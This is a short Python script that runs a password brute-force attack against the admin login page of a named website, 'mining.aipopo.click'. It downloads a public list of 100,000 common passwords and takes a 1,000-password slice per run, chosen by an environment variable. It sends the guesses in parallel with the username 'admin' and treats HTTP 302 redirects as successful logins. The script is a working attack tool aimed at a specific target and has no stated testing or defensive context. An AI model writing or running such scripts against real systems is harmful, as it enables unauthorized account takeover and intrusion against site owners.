import os, requests, concurrent.futures
IDX=int(os.environ['IDX']); B='https://mining.aipopo.click/admin/login.php'
url='https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt'
lines=requests.get(url,timeout=30).text.splitlines(); ps=lines[IDX*1000:(IDX+1)*1000]
def one(p):
    try:
        r=requests.post(B,data={'username':'admin','password':p},allow_redirects=False,timeout=12)
        return p,r.status_code
    except Exception as e: return p,-1
hits=[]; counts={}
with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
    for p,st in ex.map(one,ps):
        counts[st]=counts.get(st,0)+1
        if st==302: hits.append(p)
print('DONE',IDX,'n',len(ps),'counts',counts,'HITS',hits,flush=True)